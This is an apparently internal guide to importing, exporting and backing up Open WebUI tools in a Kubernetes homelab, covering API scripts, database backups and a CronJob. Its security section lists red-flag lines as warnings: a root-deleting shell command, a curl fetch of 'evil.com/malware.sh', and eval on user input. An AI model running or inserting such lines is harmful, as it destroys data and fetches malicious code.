---
title: "Open WebUI Tool Import/Export - Complete Guide"
summary: Tool server import/export functionality for Infrastructure as Code workflows
updated: 2025-11-05
---

## Overview

OpenWebUI provides **multiple methods** for managing tools, enabling both manual UI-based workflows and programmatic Infrastructure as Code approaches.

This guide covers:
- Tool import/export functionality
- Manual and automated workflows
- Integration with the Fluxibri IaC setup
- API-based tool management
- Best practices for tool deployment

---

## 🎯 Tool Import/Export Methods

### Method 1: Community Hub (Recommended for Quick Start)

**From OpenWebUI Community**: https://openwebui.com/tools

```
1. Browse tools at openwebui.com/tools
2. Click "Get" button on desired tool
3. Choose one of two import methods:
   a) Download as JSON export (manual import)
   b) Auto-import (enter your OpenWebUI URL)
```

**Auto-Import Steps:**
1. Click blue "Get" button
2. Enter: `http://openwebui.fluxibri.lan`
3. Click "Import to WebUI"
4. Browser automatically opens your instance and imports the tool

**Manual JSON Import:**
1. Download tool as JSON export
2. In OpenWebUI: Workspace → Tools → Import Tools
3. Upload the JSON file

---

### Method 2: Direct Python Tool Creation

Tools are Python scripts with specific structure. Create `.py` files and paste into OpenWebUI.

**Tool Structure:**
```python
"""
title: Tool Name
author: Your Name
description: What the tool does
requirements: requests, beautifulsoup4
version: 1.0.0
licence: MIT
"""

class Tools:
    """Tool class for OpenWebUI"""

    class Valves(BaseModel):
        """Admin-configurable settings"""
        api_key: str = Field(default="", description="API Key")
        base_url: str = Field(default="http://api.example.com")

    class UserValves(BaseModel):
        """User-specific settings"""
        max_results: int = Field(default=5, description="Max results to return")

    def __init__(self):
        self.valves = self.Valves()

    def my_tool_function(
        self,
        query: str,
        max_results: int = 5,
        __user__: dict = {},
        __event_emitter__=None
    ) -> str:
        """
        Tool function that models can call.

        :param query: The search query
        :param max_results: Maximum number of results
        :return: Results as string
        """
        # Your tool logic here
        return f"Results for: {query}"
```

**Key Requirements:**
1. **Type hints**: All parameters must have type hints for JSON schema generation
2. **Docstrings**: Sphinx-style documentation for each function
3. **Valves**: Configuration system for settings
4. **Return types**: Clear return type annotations

**Add to OpenWebUI:**
```
1. Copy tool code
2. Workspace → Tools → + (Add)
3. Paste code
4. Add name and description
5. Save
```

---

### Method 3: Admin Panel Export/Import (Bulk Operations)

**Export All Tools** (for backup or migration):

```
1. Open WebUI Admin Panel
2. Settings → Database
3. Click "Export All Tools"
4. Downloads JSON file with all tools
```

**Import Tools** (bulk restore):

```
1. Admin Panel → Settings → Database
2. Click "Import Tools"
3. Select JSON file
4. Confirm import
```

**Use Cases:**
- Migrating between OpenWebUI instances
- Backup before updates
- Replicating tool configurations
- Development/staging/production workflows

---

### Method 4: API-Based Import/Export (IaC/GitOps)

**Enable API Documentation:**

```bash
# Set ENV=dev to enable Swagger docs
kubectl set env statefulset/open-webui -n kubeai-system ENV=dev
kubectl rollout restart statefulset/open-webui -n kubeai-system

# Access Swagger UI
open http://openwebui.fluxibri.lan/docs
```

**Get API Key:**
```
1. OpenWebUI → Settings → Account
2. Copy API Key
```

**API Endpoints for Tools:**

```bash
# Get API token
API_KEY="your-api-key-here"
BASE_URL="http://openwebui.fluxibri.lan"

# List all tools
curl -X GET "$BASE_URL/api/v1/tools" \
  -H "Authorization: Bearer $API_KEY"

# Get specific tool
curl -X GET "$BASE_URL/api/v1/tools/{tool_id}" \
  -H "Authorization: Bearer $API_KEY"

# Export tool as JSON
curl -X GET "$BASE_URL/api/v1/tools/{tool_id}/export" \
  -H "Authorization: Bearer $API_KEY" \
  -o tool_export.json

# Import tool from JSON
curl -X POST "$BASE_URL/api/v1/tools/import" \
  -H "Authorization: Bearer $API_KEY" \
  -H "Content-Type: application/json" \
  -d @tool_export.json
```

**Note**: Exact endpoint paths may vary. Check `/docs` for current API schema.

---

### Method 5: Database-Level Backup (Complete Backup)

**Full database backup** includes all tools, functions, configs, and chats.

```bash
# Export entire database
kubectl exec -n kubeai-system open-webui-0 -- \
  sqlite3 /app/backend/data/webui.db ".backup /tmp/webui_backup.db"

# Copy to local machine
kubectl cp kubeai-system/open-webui-0:/tmp/webui_backup.db ./webui_backup.db

# Restore on new instance
kubectl cp ./webui_backup.db kubeai-system/open-webui-0:/tmp/webui_restore.db

kubectl exec -n kubeai-system open-webui-0 -- \
  sqlite3 /app/backend/data/webui.db ".restore /tmp/webui_restore.db"

# Restart OpenWebUI
kubectl delete pod open-webui-0 -n kubeai-system
```

**What's Included:**
- All tools and functions
- MCP server configurations
- User accounts and permissions
- Chat history and conversations
- Model configurations
- Prompts and system settings

---

## 🏗️ Infrastructure as Code Workflow

### Recommended IaC Strategy for Fluxibri

**Option A: Git Repository with Tool Exports**

```bash
# Repository structure
fluxibri_core/
├── deploy/
│   ├── k3s/
│   │   └── openwebui-tools/
│   │       ├── tool-websearch.json
│   │       ├── tool-calculator.json
│   │       └── tool-code-executor.json
│   └── scripts/
│       └── import-tools.sh
```

**Import script** (`scripts/import-tools.sh`):

```bash
#!/bin/bash
# Import all tools from JSON exports

API_KEY="${OPENWEBUI_API_KEY}"
BASE_URL="http://openwebui.fluxibri.lan"
TOOLS_DIR="deploy/k3s/openwebui-tools"

for tool_file in "$TOOLS_DIR"/*.json; do
    echo "Importing $(basename "$tool_file")..."
    curl -X POST "$BASE_URL/api/v1/tools/import" \
        -H "Authorization: Bearer $API_KEY" \
        -H "Content-Type: application/json" \
        -d @"$tool_file"
done
```

**Usage:**
```bash
export OPENWEBUI_API_KEY="your-api-key"
./scripts/import-tools.sh
```

---

**Option B: ConfigMap with Tool Definitions**

Store commonly used tools as ConfigMaps:

```yaml
# deploy/k3s/openwebui-tools-configmap.yaml
apiVersion: v1
kind: ConfigMap
metadata:
  name: openwebui-tools
  namespace: kubeai-system
data:
  calculator.py: |
    """
    title: Calculator Tool
    author: Fluxibri
    description: Perform mathematical calculations
    version: 1.0.0
    """

    import math

    class Tools:
        def calculate(self, expression: str) -> str:
            """Evaluate mathematical expression
            :param expression: Math expression to evaluate
            :return: Result as string
            """
            try:
                result = eval(expression, {"__builtins__": {}}, {"math": math})
                return f"Result: {result}"
            except Exception as e:
                return f"Error: {str(e)}"

  websearch.py: |
    """
    title: Web Search Tool
    author: Fluxibri
    description: Search using SearXNG
    requirements: requests
    version: 1.0.0
    """

    import requests

    class Tools:
        def search_web(self, query: str) -> str:
            """Search the web using SearXNG
            :param query: Search query
            :return: Search results
            """
            url = "http://searxng.kubeai-system.svc.cluster.local:8080/search"
            response = requests.get(url, params={"q": query, "format": "json"})
            results = response.json().get("results", [])[:3]
            return "\n".join([f"- {r['title']}: {r['url']}" for r in results])
```

**Deploy:**
```bash
kubectl apply -f deploy/k3s/openwebui-tools-configmap.yaml
```

**Import from ConfigMap** (manual step):
```bash
# Copy tool from ConfigMap to local file
kubectl get configmap openwebui-tools -n kubeai-system \
  -o jsonpath='{.data.calculator\.py}' > calculator.py

# Then manually paste into OpenWebUI Workspace → Tools
```

---

**Option C: Backup CronJob (Automated)**

Automated tool backup to Git repository:

```yaml
# deploy/k3s/openwebui-backup-cronjob.yaml
apiVersion: batch/v1
kind: CronJob
metadata:
  name: openwebui-backup
  namespace: kubeai-system
spec:
  schedule: "0 2 * * *"  # Daily at 2 AM
  jobTemplate:
    spec:
      template:
        spec:
          containers:
          - name: backup
            image: alpine/git:latest
            env:
            - name: OPENWEBUI_API_KEY
              valueFrom:
                secretKeyRef:
                  name: openwebui-api-secret
                  key: api-key
            command:
            - /bin/sh
            - -c
            - |
              apk add --no-cache curl jq

              # Export all tools
              curl -X GET "http://open-webui:8080/api/v1/tools/export" \
                -H "Authorization: Bearer $OPENWEBUI_API_KEY" \
                -o /backup/tools_backup_$(date +%Y%m%d).json

              # Commit to git (if configured)
              cd /backup
              git add .
              git commit -m "Automated tool backup $(date +%Y-%m-%d)"
              git push
            volumeMounts:
            - name: backup-storage
              mountPath: /backup
          restartPolicy: OnFailure
          volumes:
          - name: backup-storage
            persistentVolumeClaim:
              claimName: openwebui-backup-pvc
```

---

## 🔧 MCP Server Configuration

MCP servers (via mcpo) are **separate from tools** and configured differently.

**Current Fluxibri MCP Setup:**

```yaml
# deploy/k3s/mcpo.yaml (already deployed)
data:
  config.json: |
    {
      "mcpServers": {
        "fetch": {
          "command": "npx",
          "args": ["-y", "@modelcontextprotocol/server-fetch"]
        },
        "filesystem": {
          "command": "npx",
          "args": ["-y", "@modelcontextprotocol/server-filesystem", "/tmp"]
        },
        "time": {
          "command": "npx",
          "args": ["-y", "@modelcontextprotocol/server-time"]
        }
      }
    }
```

**Add MCP Servers to OpenWebUI** (manual, not exportable):

```
1. Admin Panel → External Tools → + Add Server
2. Type: MCP (Streamable HTTP)
3. Name: Fetch Tool
4. Server URL: http://mcpo.kubeai-system.svc.cluster.local:3000/fetch
5. Auth: None
6. Save
```

**Note**: MCP server configurations in OpenWebUI are stored in the database and are **not** directly exportable via JSON. They're included in full database backups only.

---

## 📦 Tool Export JSON Format

**Example tool export** (simplified):

```json
{
  "id": "tool_abc123",
  "name": "Web Search Tool",
  "description": "Search using SearXNG",
  "content": "\"\"\"\\ntitle: Web Search Tool\\nauthor: Fluxibri\\n...\\n\"\"\"\\n\\nimport requests\\n\\nclass Tools:\\n    ...",
  "meta": {
    "manifest": {
      "title": "Web Search Tool",
      "author": "Fluxibri",
      "version": "1.0.0",
      "requirements": ["requests"]
    }
  },
  "valves": {
    "searxng_url": "http://searxng.kubeai-system.svc.cluster.local:8080"
  },
  "created_at": 1730822400,
  "updated_at": 1730822400
}
```

**Key Fields:**
- `content`: Full Python source code as string
- `meta.manifest`: Tool metadata from docstring
- `valves`: Configuration values (Valves)
- Tool functions are extracted from the `Tools` class

---

## 🧪 Testing Tool Import/Export

### Test Manual Import

```bash
# 1. Export a tool from OpenWebUI
# Workspace → Tools → Select tool → Export as JSON

# 2. Import on different instance
# Workspace → Tools → Import Tools → Upload JSON
```

### Test API Import/Export

```bash
# Get your API key
API_KEY="sk-..."
BASE_URL="http://openwebui.fluxibri.lan"

# List all tools
curl -s "$BASE_URL/api/v1/tools" \
  -H "Authorization: Bearer $API_KEY" | jq

# Export specific tool
TOOL_ID="tool_abc123"
curl -s "$BASE_URL/api/v1/tools/$TOOL_ID" \
  -H "Authorization: Bearer $API_KEY" \
  -o my_tool.json
```

---

## 🚀 Recommended Workflow for Fluxibri

### Phase 1: Initial Setup (Manual)

1. **Create admin account** in OpenWebUI
2. **Configure SearXNG** web search
3. **Add MCP servers** (fetch, time, filesystem)
4. **Install essential tools** from openwebui.com/tools:
   - Web Search Tool
   - Calculator
   - Code Interpreter (if needed)
5. **Export all tools** via Admin Panel → Database → Export

### Phase 2: Backup & Version Control

```bash
# 1. Export tools to git repository
mkdir -p deploy/k3s/openwebui-tools
# Download exported JSON from Admin Panel
cp ~/Downloads/openwebui_tools_export.json deploy/k3s/openwebui-tools/

# 2. Commit to git
git add deploy/k3s/openwebui-tools/
git commit -m "feat: add OpenWebUI tool exports for IaC"
git push
```

### Phase 3: Automated Import (Future Deployments)

```bash
# When deploying fresh OpenWebUI instance:

# 1. Deploy OpenWebUI with Helm
helm upgrade --install kubeai kubeai/kubeai \
  -n kubeai-system \
  -f deploy/k3s/kubeai-values-open-webui-enhanced.yaml

# 2. Create admin account (first user)

# 3. Get API key from Settings → Account

# 4. Import tools
export OPENWEBUI_API_KEY="sk-..."
./scripts/import-tools.sh

# 5. Manually configure MCP servers (not automatable yet)
```

---

## 🛡️ Security Considerations

### Tool Safety

**Always review imported tools:**
- Tools are Python code with **full system access**
- Never import tools from untrusted sources
- Review `requirements` for suspicious packages
- Check for network calls, file operations, subprocess execution

**Safe Tools:**
- From official openwebui.com/tools
- From trusted community members
- Open source tools with code review

**Dangerous Patterns:**
```python
# ⚠️ RED FLAGS:
import os
os.system("rm -rf /")  # Shell command execution

import subprocess
subprocess.run(["curl", "evil.com/malware.sh"])  # Network access

eval(user_input)  # Code injection
```

### API Key Security

```bash
# ❌ DON'T: Hardcode API keys
API_KEY="sk-abc123"

# ✅ DO: Use Kubernetes secrets
kubectl create secret generic openwebui-api-secret \
  -n kubeai-system \
  --from-literal=api-key="sk-abc123"
```

---

## 📊 Tool Management Best Practices

### 1. Version Control

```bash
# Store tool exports in git
deploy/k3s/openwebui-tools/
├── v1.0.0/
│   ├── websearch.json
│   └── calculator.json
└── v1.1.0/
    ├── websearch.json
    ├── calculator.json
    └── code-executor.json
```

### 2. Documentation

Document each tool:
```markdown
# Tool: Web Search

**Version**: 1.0.0
**Author**: Fluxibri Team
**Dependencies**: requests
**MCP Servers Required**: None
**Configuration**: Requires SearXNG URL in Valves

## Usage
Ask the AI: "Search for latest AI news"
```

### 3. Testing

Test tools before production:
```bash
# Deploy to staging OpenWebUI first
# Test with various inputs
# Monitor for errors
# Then export and deploy to production
```

### 4. Rollback Plan

```bash
# Keep previous tool versions
cp tool_export.json tool_export_backup_$(date +%Y%m%d).json

# If issues, re-import previous version
```

---

## 🔍 Troubleshooting

### Tool Import Fails

**Problem**: "Import failed: Invalid JSON format"

**Solution:**
- Validate JSON: `jq . tool_export.json`
- Check file encoding (must be UTF-8)
- Ensure no trailing commas

### Tool Not Showing in Chat

**Problem**: Tool imported but model doesn't use it

**Causes:**
1. **Model doesn't support function calling**
   - Solution: Use GPT-4o, Llama 3.1, Mistral-small, or Gemini
2. **Tool not enabled for model**
   - Solution: Workspace → Models → Select model → Enable tool
3. **Missing type hints or docstrings**
   - Solution: Add type hints to all parameters

### API Authentication Fails

**Problem**: `401 Unauthorized`

**Solutions:**
```bash
# Check API key is valid
curl -v "$BASE_URL/api/v1/tools" \
  -H "Authorization: Bearer $API_KEY"

# Regenerate API key
# OpenWebUI → Settings → Account → Regenerate API Key
```

---

## 📚 References

- **OpenWebUI Docs**: https://docs.openwebui.com/
- **Tool Development**: https://docs.openwebui.com/features/plugin/tools/development/
- **Community Tools**: https://openwebui.com/tools
- **MCP Documentation**: https://docs.openwebui.com/features/mcp/
- **API Documentation**: Enable with `ENV=dev`, access at `/docs`
- **Tool Repository**: https://github.com/Haervwe/open-webui-tools

---

## ✅ Summary

**Available Import/Export Methods:**

| Method | Use Case | Automation | IaC-Friendly |
|--------|----------|------------|--------------|
| **Community Hub** | Quick tool installation | Manual | ❌ No |
| **JSON Export/Import** | Single tool migration | Manual | ⚠️ Partial |
| **Admin Panel Bulk Export** | Full backup | Manual | ⚠️ Partial |
| **API-Based** | Programmatic management | Automated | ✅ Yes |
| **Database Backup** | Complete system backup | Automated | ✅ Yes |

**Recommended for Fluxibri:**
1. **Manual setup** → Install essential tools from openwebui.com
2. **Export** → Backup all tools via Admin Panel
3. **Version control** → Commit JSON exports to git
4. **Future deployments** → Use API-based import script

**Not Yet IaC-Friendly:**
- MCP server configurations (manual Admin Panel setup required)
- User-specific tool settings (UserValves)
- Tool-to-model enablement mappings

**Good news**: Full database backups preserve everything, making disaster recovery simple!

---

**Next Steps for Fluxibri:**

1. ✅ Research completed
2. 🔄 Create initial tool library (recommended tools)
3. 🔄 Set up backup automation
4. 🔄 Document tool import workflow
5. 🔄 Test restore procedure

See: `docs/DEPLOYMENT_STATUS.md` for current platform status.
